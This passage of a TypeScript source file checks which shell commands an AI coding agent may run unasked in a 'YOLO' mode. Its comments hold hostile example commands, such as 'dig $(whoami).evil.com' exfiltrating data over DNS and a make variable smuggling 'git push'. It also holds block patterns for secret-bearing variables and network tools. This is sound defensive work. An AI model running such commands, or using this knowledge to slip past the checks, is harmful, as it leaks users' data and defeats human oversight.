 * @param command The command line.
 * @returns The command with values filled in, or the command unchanged when it sets none.
 */
export function fillVariables(command: string): string {
  const values = new Map<string, string[]>();
  for (const words of shellSegments(command)) {
    for (let index = 0; index < words.length; index += 1) {
      const word = words[index];
      const assignment = !word.dynamic && /^([A-Za-z_][A-Za-z0-9_]*)\+?=(.*)$/s.exec(word.text);
      if (assignment) {
        values.set(assignment[1], [...(values.get(assignment[1]) ?? []), assignment[2]]);
      }
      if ((word.text === "for" || word.text === "select") && words[index + 1] && words[index + 2]?.text === "in") {
        const loopValues = words.slice(index + 3).filter((item) => !item.redirect).map((item) => item.text);
        values.set(words[index + 1].text, [...(values.get(words[index + 1].text) ?? []), ...loopValues]);
      }
    }
  }
  if (values.size === 0) {
    return command;
  }
  return command.replace(/\$\{([A-Za-z_][A-Za-z0-9_]*)\}|\$([A-Za-z_][A-Za-z0-9_]*)/g, (match, braced: string | undefined, plain: string | undefined) => {
    const found = values.get(braced ?? plain ?? "");
    return found === undefined ? match : found.join(" ");
  });
}

/**
 * Whether the command names a file in RyanBot's saved tool output that is a link (or has another name elsewhere), which
 * could lead out of that folder to a login or a settings file. Writing there asks anyway, so this only matters for a
 * link that got there some other way.
 * @param command The command line, with variables filled in.
 * @returns Whether it should still ask in YOLO.
 */
function linkedToolResult(command: string): boolean {
  for (const match of command.matchAll(/(?:~|\/[^\s'";|&)]*?)\/\.qbdcode\/claude-accounts\/[^\s/'"]+\/projects\/[^\s/'"]*-RyanBot\/[0-9a-f-]{36}\/tool-results(?:\/[^\s/'";|&)]+)?/gi)) {
    const path = match[0].startsWith("~") ? `${homedir()}${match[0].slice(1)}` : match[0];
    try {
      const stats = lstatSync(path);
      if (stats.isSymbolicLink() || (stats.isFile() && stats.nlink > 1)) {
        return true;
      }
    } catch {
      // A file that isn't there yet can't lead anywhere.
    }
  }
  return false;
}

/**
 * Whether one simple command is allowed: past variable assignments, redirects and shell keywords, its program must be
 * a literal name (no variable, wildcard or `{a,b}`) with a rule in YOLO_PROGRAMS that accepts its arguments.
 * @param words The simple command.
 * @returns Whether it runs without asking.
 */
function segmentRuns(segment: readonly ShellWord[]): boolean {
  if (segment.some((word) => word.redirect && word.dynamic)) {
    return false;
  }
  // `ls -d /Library/{JAMF,Kandji}` is checked as the words the shell makes of it, so a rule sees each one.
  const words = expandBraces(segment);
  if (words === null) {
    return false;
  }
  let index = 0;
  const assigned: string[] = [];
  while (index < words.length) {
    const word = words[index];
    const keyword = !word.dynamic && !word.fromList && SHELL_KEYWORDS.has(word.text);
    // `a=$(ls …)` sets a shell variable from a command, which is checked on its own. The shell reader marks it only
    // when `NAME=` is written out: `${x}a=b ls` is a word bash expands and runs, not an assignment.
    const assignment = word.assignment && !word.fromList ? /^([A-Za-z_][A-Za-z0-9_]*)=/.exec(word.text) : null;
    if (assignment) {
      assigned.push(assignment[1]);
    }
    if (word.redirect || keyword || assignment) {
      index += 1;
      continue;
    }
    break;
  }
  if (index >= words.length) {
    // `F=/some/file;` on its own sets a shell variable that no program sees unless it's exported, so only the
    // shell's own variables and ones that may already be exported ask.
    return !assigned.some((name) => shellVariableSteers(name));
  }
  if (assigned.some((name) => variableSteers(name))) {
    return false;
  }
  const program = words[index];
  if (program.dynamic || program.glob) {
    return false;
  }
  // A loop's header lists values, not a command; commands inside `$(…)` in it are checked on their own. Its variable
  // is set like any other, so `for EDITOR in …` asks.
  if (program.text === "for" || program.text === "select") {
    const name = words[index + 1];
    return name !== undefined && !name.dynamic && !variableSteers(name.text);
  }
  const args = words.slice(index + 1).filter((word) => !word.redirect);
  // A script in the project (./run.sh) is YOLO's bargain, like `node script.js`.
  if (program.text.startsWith("./") || program.text.startsWith("../")) {
    return true;
  }
  const rule = YOLO_PROGRAMS[baseName(program.text)];
  return rule !== undefined && rule(args);
}

/**
 * Whether a shell built-in like `exit 0` or a read-only command can run: only written-out words, nothing worked out at run time.
 * @param args The words after the program.
 * @returns True when no word is dynamic.
 */
function staticArgsRun(args: readonly ShellWord[]): boolean {
  return args.every((word) => !word.dynamic);
}

/**
 * Whether a `profiles` command only reports: `status` or `list`, with nothing but `-type <kind>` and `-user <name>`.
 * @param args The words after `profiles`.
 * @returns True for a report.
 */
function profilesRuns(args: readonly ShellWord[]): boolean {
  if (!["status", "list"].includes(args[0]?.text ?? "") || !staticArgsRun(args)) {
    return false;
  }
  // Redirects are already gone, but `2>&1` leaves its `2` behind; a lone digit can't change what `profiles` does.
  const options = args.filter((word) => !/^\d$/.test(word.text));
  for (let index = 1; index < options.length; index += 2) {
    if (!["-type", "-user"].includes(options[index].text) || options[index + 1] === undefined || options[index + 1].text.startsWith("-")) {
      return false;
    }
  }
  return true;
}

/**
 * Turns each word with one plain `{a,b,c}` list into the words the shell makes of it (`x{a,b}y` → `xay`, `xby`).
 * Ranges (`{1..3}`), nested or several lists, and lists inside a variable aren't worked out, so they still ask.
 * @param words A simple command's words.
 * @returns The words with their lists expanded, or null when one can't be.
 */
function expandBraces(words: readonly ShellWord[]): ShellWord[] | null {
  const expanded: ShellWord[] = [];
  for (const word of words) {
    if (!word.brace) {
      expanded.push(word);
      continue;
    }
    const list = /^([^{}]*)\{([^{}]*,[^{}]*)\}([^{}]*)$/.exec(word.text);
    if (!list || word.dynamic || !word.plainBrace) {
      return null;
    }
    for (const choice of list[2].split(",")) {
      expanded.push({ ...word, text: `${list[1]}${choice}${list[3]}`, brace: false, plainBrace: false, assignment: false, fromList: true });
    }
  }
  return expanded;
}

/**
 * Whether setting a variable could change what a program does: git reads `GIT_SSH_COMMAND` and `GIT_CONFIG_*`, docker
 * `DOCKER_HOST`, npm `npm_config_*`, node `NODE_OPTIONS`, and so on. Names with a lowercase letter are the shell's
 * own variables (`d`, `count`), apart from npm's settings and proxies; an all-capitals name must be on SAFE_VARIABLES.
 * @param name The variable's name.
 * @returns Whether setting or exporting it should ask.
 */
function variableSteers(name: string): boolean {
  if (/_config_|^npm_|^yarn_|_proxy$/i.test(name)) {
    return true;
  }
  return /^[A-Z0-9_]+$/.test(name) && !SAFE_VARIABLES.test(name);
}

/**
 * Whether setting a variable on its own (`NAME=value;`, no program after it) could change what runs. The shell reads
 * some itself (PATH, IFS, PS4, BASH_ENV…), and one already exported (EDITOR, GIT_DIR, AWS_PROFILE…) stays exported
 * with the new value, so those ask, as does any name already in the environment RyanBot runs in (LESSOPEN set up by
 * Homebrew, Claude Code's own CLAUDECODE) and the lowercase proxies curl and git read. A name like F, DIR, OUT or LOGS
 * that isn't exported is only the shell's.
 * @param name The variable's name.
 * @returns Whether that assignment should ask.
 */
function shellVariableSteers(name: string): boolean {
  return (
    /_config_|^npm_|^yarn_|_proxy$/i.test(name) ||
    STEERING_VARIABLE.test(name) ||
    AGENT_VARIABLE.test(name) ||
    Object.prototype.hasOwnProperty.call(process.env, name)
  );
}

/** Variables Claude Code, QbDCode and pagers set or read that may be exported in RyanBot's shell without being in ours. */
const AGENT_VARIABLE = /^(CLAUDE.*|QBDCODE.*|ANTHROPIC.*|MCP_.*|LESS.*|MAN.*|BC_.*|LEDGER.*|OLDPWD|PWD|TERM.*)$/;

/** Variables the shell reads itself, or that programs read and that may already be exported. */
const STEERING_VARIABLE =
  /^(PATH|IFS|HOME|CDPATH|ENV|BASH_ENV|BASH_.*|SHELLOPTS|BASHOPTS|PS\d|PROMPT_COMMAND|GLOBIGNORE|EXECIGNORE|POSIXLY_CORRECT|ZDOTDIR|FPATH|EDITOR|VISUAL|PAGER|BROWSER|SHELL|TMPDIR|USER|LOGNAME|MAIL.*|HIST.*|LD_.*|DYLD_.*|GIT_.*|SSH_.*|GPG_.*|AWS_.*|GH_.*|GITHUB_.*|GITLAB_.*|DOCKER_.*|KUBECONFIG|CLAUDE_.*|ANTHROPIC_.*|OPENAI_.*|NODE_.*|NPM_.*|YARN_.*|PNPM_.*|PYTHON.*|PIP_.*|VIRTUAL_ENV|CONDA_.*|PERL.*|RUBY.*|GEM_.*|BUNDLE_.*|JAVA.*|GRADLE_.*|MAVEN_.*|GO.*|CARGO_.*|RUSTUP_.*|CURL_.*|WGET.*|HTTPS?_PROXY|ALL_PROXY|NO_PROXY|SSL_.*|REQUESTS_.*|.*_OPTIONS|.*_OPTS|.*_FLAGS|.*_TOKEN|.*_KEY|.*_SECRET|.*PASSWORD.*|.*_CONFIG.*|.*_COMMAND|.*_CMD|.*_HOME|.*_PATH|.*_HOST|.*_URL|.*_ENDPOINT.*|.*_PROFILE|.*_REGION)$/;

/** All-capitals variables that only change formatting, time zone, mode or logging, never which program runs or where it connects. */
const SAFE_VARIABLES =
  /^(TZ|LANG|LANGUAGE|LC_[A-Z]+|CI|NODE_ENV|DEBUG|FORCE_COLOR|NO_COLOR|CLICOLOR(_FORCE)?|TERM|COLUMNS|LINES|PORT|MODE|VERBOSE|LOG_LEVEL|RUST_LOG|RUST_BACKTRACE|GOOS|GOARCH|CGO_ENABLED|PYTHONUNBUFFERED|PYTHONDONTWRITEBYTECODE|PYTHONWARNINGS|NODE_NO_WARNINGS|HUSKY|SKIP_[A-Z0-9_]+|VITE_[A-Z0-9_]+|VITEST_[A-Z0-9_]+|TIMING|UPDATE_SNAPSHOTS?|HEADLESS|GIT_TERMINAL_PROMPT)$/;

/** Words that start or end a shell construct; the command after them is what runs. */
const SHELL_KEYWORDS = new Set(["then", "do", "else", "elif", "if", "while", "until", "!", "{", "}", "fi", "done", "esac", "in"]);

/** A rule for a program's arguments in YOLO: true when that use runs without a card. */
type ArgsRule = (args: readonly ShellWord[]) => boolean;

/** Programs that only work on this Mac, whatever their arguments; writes to secrets and persistent files are checked separately. */
const LOCAL_PROGRAMS = [
  "ls", "cat", "head", "tail", "wc", "file", "stat", "du", "df", "pwd", "echo", "printf", "which", "whereis", "type", "whoami", "id",
  "hostname", "date", "cal", "uname", "sw_vers", "uptime", "ps", "pgrep", "lsof", "top", "mdfind", "mdls", "sort", "uniq", "cut", "tr",
  "jq", "yq", "diff", "cmp", "comm", "paste", "join", "column", "fold", "fmt", "nl", "rev", "tac", "seq", "basename", "dirname",
  "realpath", "readlink", "true", "false", "test", "[", "[[", ":", "sleep", "mkdir", "rmdir", "touch", "cp", "mv", "rm", "ln", "chmod",
  "tee", "less", "more", "od", "xxd", "hexdump", "strings", "shasum", "md5", "md5sum", "sha1sum", "sha256sum", "base64", "gzip",
  "gunzip", "zcat", "xz", "unxz", "bzip2", "bunzip2", "tree", "bat", "sips", "plutil", "xattr", "kill", "pkill", "killall",
  "mktemp", "split", "iconv", "nm", "otool", "lipo", "codesign", "tput", "clear", "system_profiler", "pmset", "afplay", "pbcopy",
  "pbpaste", "cd", "pushd", "popd", "unset", "shift", "wait", "umask", "read", "local", "sed", "tsc", "vitest", "jest", "mocha",
  "eslint", "prettier", "biome", "ruff", "black", "isort", "mypy", "flake8", "pytest", "ninja", "xcodebuild",
  "swiftc", "clang", "gcc", "g++", "javac", "java", "turbo", "vite", "electron-vite", "playwright",
  // Read-only Mac diagnostics (their changing modes need sudo or a recovery boot).
  // exiftool is left out on purpose: `-if 'system(…)'` and `-config file` run Perl.
  "vm_stat", "iostat", "ioreg", "kextstat", "w", "who", "last", "nproc", "locale", "getconf", "zipinfo", "stapler",
];

/**
 * Network lookups run only when every argument is written out, since `dig $(whoami).evil.com` sends data out, and
 * never read a file or standard input: `dig -f notes.txt @evil.com` and a bare `nslookup` send each line as a query.
 */
const LOOKUP_PROGRAMS = ["dig", "nslookup", "host", "ping", "traceroute", "whois"];

/**
 * Whether a network lookup sends only what is written on its command line.
 * @param name The program's base name.
 * @param args Its arguments.
 * @returns Whether it may run in YOLO.
 */
function lookupRuns(name: string, args: readonly ShellWord[]): boolean {
  if (args.some((arg) => arg.dynamic || arg.text === "-")) {
    return false;
  }
  if (name === "dig") {
    return !args.some((arg) => /^-[fk]/.test(arg.text));
  }
  if (name === "nslookup") {
    return args.some((arg) => !arg.text.startsWith("-"));
  }
  return true;
}

/** Package-manager subcommands that stay on this Mac (installing downloads, which only reads from the internet). */
const PACKAGE_LOCAL = new Set([
  "test", "t", "tst", "run", "run-script", "start", "build", "install", "i", "ci", "add", "remove", "rm", "uninstall", "un", "update",
  "up", "upgrade", "outdated", "ls", "list", "ll", "la", "view", "info", "show", "why", "explain", "audit", "exec", "x", "dlx", "create",
  "init", "pack", "prune", "dedupe", "rebuild", "link", "unlink", "help", "version", "doctor", "cache", "root", "bin", "prefix", "fund",
]);

/** Package-manager words that publish, log in or change who can do what; never run as a script name either. */
const PACKAGE_ACCOUNT = new Set([...PUBLISH_WORDS, "logout", "token", "access", "team", "org", "hook", "star", "unstar", "profile", "npm"]);

/** git subcommands that stay on this Mac or only download. Push, send-email and anything not here ask. */
const GIT_LOCAL = new Set([
  "status", "log", "diff", "show", "blame", "shortlog", "describe", "rev-parse", "ls-files", "grep", "branch", "tag", "checkout",
  "switch", "restore", "add", "rm", "mv", "commit", "stash", "fetch", "pull", "merge", "rebase", "cherry-pick", "revert", "reset",
  "clean", "init", "clone", "worktree", "remote", "config", "for-each-ref", "rev-list", "merge-base", "cat-file", "show-ref", "reflog",
  "bisect", "submodule", "apply", "am", "format-patch", "notes", "archive", "gc", "fsck", "count-objects", "ls-remote", "symbolic-ref",
  "name-rev", "cherry", "range-diff", "whatchanged", "help", "version", "ls-tree", "diff-tree", "diff-index", "var", "check-ignore",
  "check-attr", "maintenance", "sparse-checkout", "prune", "repack", "verify-commit", "verify-tag",
]);

/** git options before the subcommand that take no value. Any other option asks. */
const GIT_PLAIN_FLAGS = new Set(["--no-pager", "-P", "--bare", "--no-replace-objects", "--literal-pathspecs", "--no-optional-locks", "--version", "--help"]);

/** git long options that run a program or write a file; also caught when shortened, as git accepts. */
const GIT_RUN_OPTIONS = ["upload-pack", "receive-pack", "exec", "output", "ext-diff", "textconv", "open-files-in-pager", "extcmd", "tool"];

/** git subcommands whose read-only use of a file isn't writing it, for the persistent-file check. */
const GIT_READERS = new Set(["add", "status", "diff", "log", "show", "blame", "grep", "ls-files"]);

/** The home folder or the whole disk, as a search or extract target: `~`, `$HOME`, `/Users/you`, `/`. */
const HOME_ISH = /^(~|\/Users\/[^/]+|\/Users|\/)\/?$/;

/** Python modules that are fine to run with `-m`. */
const PYTHON_MODULES = new Set(["pytest", "pip", "venv", "json.tool", "unittest","mypy", "black", "ruff", "isort", "build", "coverage", "pydoc", "doctest", "py_compile", "compileall", "site"]);

/** What each allowed program may do in YOLO. A program missing here asks. */
const YOLO_PROGRAMS: Readonly<Record<string, ArgsRule>> = {
  ...Object.fromEntries(LOCAL_PROGRAMS.map((name) => [name, (): boolean => true])),
  ...Object.fromEntries(LOOKUP_PROGRAMS.map((name) => [name, (args: readonly ShellWord[]): boolean => lookupRuns(name, args)])),
  grep: (args) => searchRuns("grep", args),
  egrep: (args) => searchRuns("grep", args),
  fgrep: (args) => searchRuns("grep", args),
  rg: (args) => searchRuns("rg", args),
  ag: (args) => searchRuns("rg", args),
  fd: (args) => searchRuns("rg", args),
  find: findRuns,
  awk: awkRuns,
  gawk: awkRuns,
  tar: (args) => tarRuns(args),
  bsdtar: (args) => tarRuns(args),
  unzip: (args) => !args.some((arg) => HOME_ISH.test(arg.text)),
  ditto: (args) => !args.some((arg) => HOME_ISH.test(arg.text)),
  rsync: rsyncRuns,
  curl: curlRuns,
  wget: (args) => !args.some((arg) => arg.dynamic || /^(--(post|method|body|execute)|-[A-Za-z]*e)/.test(arg.text)),
  git: gitRuns,
  gh: ghRuns,
  npm: (args) => packageManagerRuns("npm", args),
  pnpm: (args) => packageManagerRuns("pnpm", args),
  yarn: (args) => packageManagerRuns("yarn", args),
  bun: (args) => packageManagerRuns("bun", args),
  node: (args) => interpreterRuns(args, "node"),
  nodejs: (args) => interpreterRuns(args, "node"),
  python: (args) => interpreterRuns(args, "python"),
  python3: (args) => interpreterRuns(args, "python"),
  ruby: interpreterRuns,
  perl: interpreterRuns,
  php: interpreterRuns,
  // `deno eval` and the REPL run inline code; only these subcommands run files.
  deno: (args) => args[0]?.text === "run" ? interpreterRuns(args.slice(1), "deno") : subcommandIn(args, ["test", "fmt", "lint", "check", "task", "info", "--version"]),
  lua: interpreterRuns,
  Rscript: interpreterRuns,
  tsx: interpreterRuns,
  "ts-node": interpreterRuns,
  "vite-node": interpreterRuns,
  cmake: (args) => !args.some((arg) => arg.dynamic || /^-E$|^-P$|^\/dev\//.test(arg.text)),
  sh: shellRuns,
  bash: shellRuns,
  zsh: shellRuns,
  dash: shellRuns,
  time: (args) => segmentRuns(args),
  nohup: (args) => segmentRuns(args),
  nice: (args) => segmentRuns(args[0]?.text === "-n" ? args.slice(2) : /^-\d+$/.test(args[0]?.text ?? "") ? args.slice(1) : args),
  timeout: timeoutRuns,
  command: (args) => /^-[vV]$/.test(args[0]?.text ?? "") || segmentRuns(args[0]?.text === "-p" ? args.slice(1) : args),
  caffeinate: caffeinateRuns,
  env: envRuns,
  export: (args) => namesSafe(args) && args.some((arg) => !arg.text.startsWith("-")),
  declare: (args) => namesSafe(args) && args.some((arg) => !arg.text.startsWith("-") && !arg.text.startsWith("+")),
  typeset: (args) => namesSafe(args) && args.some((arg) => !arg.text.startsWith("-") && !arg.text.startsWith("+")),
  local: namesSafe,
  readonly: namesSafe,
  read: namesSafe,
  // `set -a` exports every variable set after it, which namesSafe can't see.
  // `set -a` exports every variable set after it, and `set -k` passes `NAME=value` words anywhere on a line into the
  // program's environment; namesSafe can see neither.
  set: (args) => args.length > 0 && !args.some((arg) => /^[-+][A-Za-z]*[ak]/.test(arg.text) || /^(allexport|keyword)$/.test(arg.text)),
  aws: (args) => !cloudOutward(args) || s3DownloadToTmp(args),
  gcloud: (args) => !cloudOutward(args),
  az: (args) => !cloudOutward(args),
  kubectl: (args) => !cloudOutward(args),
  helm: (args) => !cloudOutward(args),
  terraform: (args) => !cloudOutward(args),
  tofu: (args) => !cloudOutward(args),
  eksctl: (args) => !cloudOutward(args),
  doctl: (args) => !cloudOutward(args),
  docker: dockerRuns,
  podman: dockerRuns,
  // Mac tools that read in some modes and change settings in others: only the reading modes run without a card.
  log: (args) => subcommandIn(args, ["show", "stream", "stats", "help"]),
  spctl: spctlRuns,
  diskutil: (args) => subcommandIn(args, ["list", "info", "activity", "listFilesystems"]),
  sysctl: (args) => args.every((arg) => !arg.dynamic && arg.text !== "-w" && !arg.text.includes("=")),
  // Plain `scutil` reads commands (including `set`) from standard input.
  scutil: (args) => ["--get", "--dns", "--proxy", "--nwi", "-r"].includes(args[0]?.text ?? "") && args.every((arg) => !arg.dynamic),
  csrutil: (args) => args.length === 1 && args[0].text === "status",
  exit: staticArgsRun,
  return: staticArgsRun,
  break: staticArgsRun,
  continue: staticArgsRun,
  profiles: profilesRuns,
  pkgutil: (args) => args.every((arg) => !arg.dynamic) && /^--(pkgs|files|pkg-info|file-info|check-signature|payload-files|pkgs-plist|pkg-info-plist|export-plist)$/.test(args[0]?.text ?? ""),
  networksetup: (args) => /^-(get|list|print|version|help)/.test(args[0]?.text ?? ""),
  tmutil: (args) => subcommandIn(args, ["listbackups", "status", "destinationinfo", "latestbackup", "listlocalsnapshots", "machinedirectory", "version"]),
  // Only the list of what's mounted: mounting with arguments can reach a network share.
  mount: (args) => args.length === 0,
  // Disk images on this Mac: looking inside a downloaded installer. A link (`http://…`) would fetch from the network.
  hdiutil: (args) =>
    ["attach", "detach", "eject", "info", "imageinfo", "verify", "isencrypted"].includes(args[0]?.text ?? "") &&
    args.every((arg) => !arg.dynamic && !/:\/\//.test(arg.text)),
  // `-p` copies the Spotlight index out to a network volume, so only status (-s) and verbose (-v) run.
  mdutil: (args) => args.length > 0 && args.every((arg) => !arg.dynamic && (/^-[sv]+$/.test(arg.text) || !arg.text.startsWith("-"))) && args.some((arg) => /^-v*s/.test(arg.text)),
  brew: (args) => subcommandIn(args, ["info", "list", "ls", "search", "outdated", "deps", "uses", "desc", "config", "leaves", "install", "upgrade", "uninstall", "reinstall", "update", "doctor", "cleanup", "--prefix", "--version", "home"]),
  cargo: (args) => subcommandIn(args, ["build", "b", "test", "t", "run", "r", "check", "c", "fmt", "clippy", "doc", "bench", "clean", "tree", "metadata", "update", "add", "remove", "new", "init", "--version"]),
  // `go env -w` saves settings every later build reads (`GOFLAGS=-toolexec=…` runs a program on each build).
  go: (args) => !(args[0]?.text === "env" && args.some((arg) => /^-[wu]$/.test(arg.text))) && subcommandIn(args, ["build", "test", "run", "vet", "fmt", "mod", "get", "list", "version", "env", "doc", "generate", "install", "clean", "work"]),
  swift: (args) => subcommandIn(args, ["build", "test", "run", "package", "--version"]),
  pip: (args) => subcommandIn(args, ["install", "list", "show", "freeze", "uninstall", "download", "check", "--version"]),
  pip3: (args) => subcommandIn(args, ["install", "list", "show", "freeze", "uninstall", "download", "check", "--version"]),
  uv: (args) => subcommandIn(args, ["sync", "pip", "venv", "add", "remove", "lock", "tree", "python", "init", "version", "export", "--version"]) || (args[0]?.text === "run" && execRuns(args.slice(1))),
  poetry: (args) => subcommandIn(args, ["install", "add", "remove", "lock", "show", "update", "build", "check", "env", "--version"]) || (args[0]?.text === "run" && execRuns(args.slice(1))),
  nx: (args) => args[0]?.text === "exec" ? execRuns(args.slice(1)) : !args.some((arg) => arg.dynamic || PUBLISH_WORDS.has(arg.text)),
  npx: execRuns,
  pnpx: execRuns,
  bunx: execRuns,
  make: makeRuns,
  zip: (args) => !args.some((arg) => /^(-TT|--unz)/.test(arg.text)),
  gnutar: (args) => tarRuns(args),
  // Only web pages, files and apps: any other link (`mailto:`, `shortcuts://run-shortcut`, `slack:`) can act for you.
  open: (args) => !args.some((arg) => arg.dynamic || (/^[a-z][a-z0-9+.-]*:/i.test(arg.text) && !/^(https?|file):/i.test(arg.text))),
  // The verb must come first: in `defaults -host read write …`, `read` is the host and the verb is `write`.
  defaults: (args) => ["read", "domains", "read-type", "find", "help"].includes(args[0]?.text ?? ""),
  launchctl: (args) => subcommandIn(args, ["list", "print", "print-disabled", "blame", "version", "help", "error"]),
  crontab: (args) => args.length === 1 && args[0].text === "-l",
  sqlite3: sqliteRuns,
  ffmpeg: ffmpegRuns,
  ffprobe: ffmpegRuns,
  "electron-builder": (args) => !args.some((arg, at) => /^--publish=(?!never$)/.test(arg.text) || ((arg.text === "--publish" || arg.text === "-p") && args[at + 1]?.text !== "never")),
  mvn: (args) => !args.some((arg) => /^(deploy|release|publish|upload)/i.test(arg.text)),
  gradle: (args) => !args.some((arg) => /^(deploy|release|publish|upload)/i.test(arg.text)),
};

/**
 * A package runner (`npx`, `uv run`, `pnpm exec`) runs the program it names. A program YOLO knows goes through its own
 * rule (`npx git push` asks); a package's tool (`npx vitest`) is YOLO's bargain, like a script, unless it is one that
 * deploys or publishes. `-c` runs shell code, so it asks.
 * @param args The words after the runner.
 * @returns Whether it runs without asking.
 */
function execRuns(args: readonly ShellWord[]): boolean {
  let index = 0;
  while (index < args.length && args[index].text.startsWith("-")) {
    const flag = args[index].text;
    if (args[index].dynamic || /^(-c|--call|-e|--eval)(=|$)/.test(flag)) {
      return false;
    }
    if (flag === "--") {
      index += 1;
      break;
    }
    // Only known options: one that takes a value we don't know about would make its value look like the program.
    if (/^(-p|--package|--with|--from|--python|--group|--env-file|--directory|--project|--projects)$/.test(flag)) {
      index += 2;
    } else if (/^(-y|--yes|-q|--quiet|--silent|--no-install|--prefer-offline|--offline|--frozen|--locked|--no-sync|--isolated|--(package|with|from|python|group|directory|project|projects)=\S+)$/.test(flag)) {
      index += 1;
    } else {
      return false;
    }
  }
  const program = args[index];
  if (program === undefined || program.dynamic) {
    return false;
  }
  const name = baseName(program.text).replace(/@[^/]*$/, "");
  if (OUTWARD_PACKAGES.test(name) || args.slice(index + 1).some((arg) => PUBLISH_WORDS.has(arg.text))) {
    return false;
  }
  return YOLO_PROGRAMS[name] === undefined || segmentRuns(args.slice(index));
}

/** Command-line tools, usually run through npx, that deploy, publish or send. */
const OUTWARD_PACKAGES =
  /^(vercel|netlify|netlify-cli|firebase|firebase-tools|wrangler|serverless|sls|cdk|aws-cdk|pulumi|heroku|surge|gh-pages|np|semantic-release|release-it|lerna|changeset|@changesets\/cli|clasp|eas|eas-cli|expo|fly|flyctl|railway|render|amplify|@aws-amplify\/cli|ntl|now|ssh|scp|rsync|curl|wget)$/;

/**
 * tar is fine unless it runs a program for compression (`--use-compress-program`, `-I`, `--to-command`, `--checkpoint-action=exec`)
 * or unpacks over the home folder.
 * @param args tar's arguments.
 * @returns Whether it runs without asking.
 */
function tarRuns(args: readonly ShellWord[]): boolean {
  return !args.some((arg) => {
    const long = /^--([a-z-]+)/.exec(arg.text);
    // tar accepts any unambiguous shortening of a long option (`--use-compress-prog`).
    const risky = long !== null && long[1].length >= 2 && TAR_RISKY_OPTIONS.some((option) => option.startsWith(long[1]));
    // `-s` / `--transform` rename files as they unpack, so `x/` could land in `.git/`.
    return arg.dynamic || HOME_ISH.test(arg.text) || risky || /^-[A-Za-z]*[IFs]/.test(arg.text);
  });
}

/** tar options that run a program or rename what it unpacks. */
const TAR_RISKY_OPTIONS = ["use-compress-program", "to-command", "checkpoint-action", "info-script", "new-volume-script", "rsh-command", "rmt-command", "transform", "xform", "substitute", "lzop", "zstd-program", "options"];

/**
 * make runs a Makefile's recipes, YOLO's bargain like a script, but not one handed in on standard input
 * (`-f -`, `-sf-`, `--fil=-`), `--eval`/`-E` code, or a variable set to a command on the line (`CC='git push;cc'`).
 * @param args make's arguments.
 * @returns Whether it runs without asking.
 */
function makeRuns(args: readonly ShellWord[]): boolean {
  return !args.some((arg, at) => {
    const text = arg.text;
    const stdin = text === "-" || /=-$/.test(text) || /^-[A-Za-z]*f-$/.test(text) || text.includes("/dev/") || (/^-[A-Za-z]*f$/.test(text) && (args[at + 1]?.text ?? "-") === "-");
    const code = /^--e/.test(text) || /^-[A-Za-z]*E/.test(text);
    const command = /^[A-Za-z_][A-Za-z0-9_]*=.*[\s;|&`$()<>]/.test(text);
    return arg.dynamic || stdin || code || command;
  });
}

/**
 * sqlite3 runs a statement given on the command line. Dot-commands that run programs or touch other files (`.shell`,
 * `.system`, `.output`, `.load`… and any shortening of them, which sqlite3 accepts), `writefile()`/`edit()`, `-cmd` and
 * `-init` ask, and so does sqlite3 with no statement, since it then reads commands from standard input (a pipe or here-document).
 * @param args sqlite3's arguments.
 * @returns Whether it runs without asking.
 */
function sqliteRuns(args: readonly ShellWord[]): boolean {
  // Any mention of these functions asks, however it's quoted or commented (`edit/**/(`, `"edit"(`).
  if (args.some((arg) => arg.dynamic || /^-(cmd|init)$/.test(arg.text) || /load_extension|writefile|readfile|edit|fts3_tokenizer/i.test(arg.text))) {
    return false;
  }
  const words = args.filter((arg) => !arg.text.startsWith("-"));
  if (words.length < 2) {
    return false;
  }
  return !words.some((arg) => arg.text.split(/[\n;]/).some((line) => {
    const dot = /^\s*\.([A-Za-z]+)/.exec(line);
    return dot !== null && SQLITE_RISKY_DOT.some((command) => command.startsWith(dot[1].toLowerCase()));
  }));
}

/** sqlite3 dot-commands that run programs, write or read other files, or open another database. */
const SQLITE_RISKY_DOT = ["shell", "system", "load", "output", "once", "import", "excel", "open", "save", "backup", "restore", "cd", "log", "read", "trace", "clone", "archive", "ar", "dbconfig", "testctrl", "filectrl", "nonce"];

/**
 * @param args The arguments of a command that sets or exports variables (`export`, `declare`, `read`).
 * @returns Whether none of them names a variable that steers a program (variableSteers), or is only known when it runs.
 */
function namesSafe(args: readonly ShellWord[]): boolean {
  return args.every((arg) => !arg.dynamic && (arg.text.startsWith("-") || arg.text.startsWith("+") || !variableSteers(arg.text.split("=")[0])));
}

/**
 * @param args A program's arguments.
 * @param allowed Its subcommands that are fine.
 * @returns Whether the first word that isn't an option is one of them.
 */
function subcommandIn(args: readonly ShellWord[], allowed: readonly string[]): boolean {
  const sub = args.find((arg) => !arg.text.startsWith("-")) ?? args[0];
  return sub !== undefined && !sub.dynamic && allowed.includes(sub.text);
}

/**
 * A search over the whole home folder or disk asks, since it can find keys without naming where they are.
 * @param name grep, or rg for the searchers that always go into folders.
 * @param args Its arguments.
 * @returns Whether it runs without asking.
 */
function searchRuns(name: "grep" | "rg", args: readonly ShellWord[]): boolean {
  const recursive = name === "rg" || args.some((arg) => /^-[A-Za-z]*[rR]/.test(arg.text) || arg.text === "--recursive");
  return !(recursive && args.some((arg) => !arg.text.startsWith("-") && HOME_ISH.test(arg.text)));
}

/**
 * `find` is fine, but each command after -exec, -execdir, -ok or -okdir must be allowed too, and it may not run one
 * over the whole home folder.
 * @param args find's arguments.
 * @returns Whether it runs without asking.
 */
function findRuns(args: readonly ShellWord[]): boolean {
  for (let index = 0; index < args.length; index += 1) {
    if (/^-(exec|execdir|ok|okdir)$/.test(args[index].text)) {
      if (args.some((arg) => HOME_ISH.test(arg.text))) {
        return false;
      }
      const end = args.findIndex((arg, at) => at > index && (arg.text === ";" || arg.text === "+"));
      if (!segmentRuns(args.slice(index + 1, end === -1 ? undefined : end))) {
        return false;
      }
    }
  }
  return true;
}

/**
 * awk can run commands (`system(…)`, `"cmd" | getline`, `print | "cmd"`, `|&`), so a program using either, or any
 * single pipe, asks. awk's "or" (`||`) is not a pipe and runs.
 * @param args awk's arguments.
 * @returns Whether it runs without asking.
 */
function awkRuns(args: readonly ShellWord[]): boolean {
  return !args.some((arg) => arg.dynamic || /system|getline|\|/.test(arg.text.replace(/\|\|/g, "")));
}

/**
 * rsync between folders on this Mac is fine; to another machine (`host:path`, `rsync://`) or with its own remote shell asks.
 * @param args rsync's arguments.
 * @returns Whether it runs without asking.
 */
function rsyncRuns(args: readonly ShellWord[]): boolean {
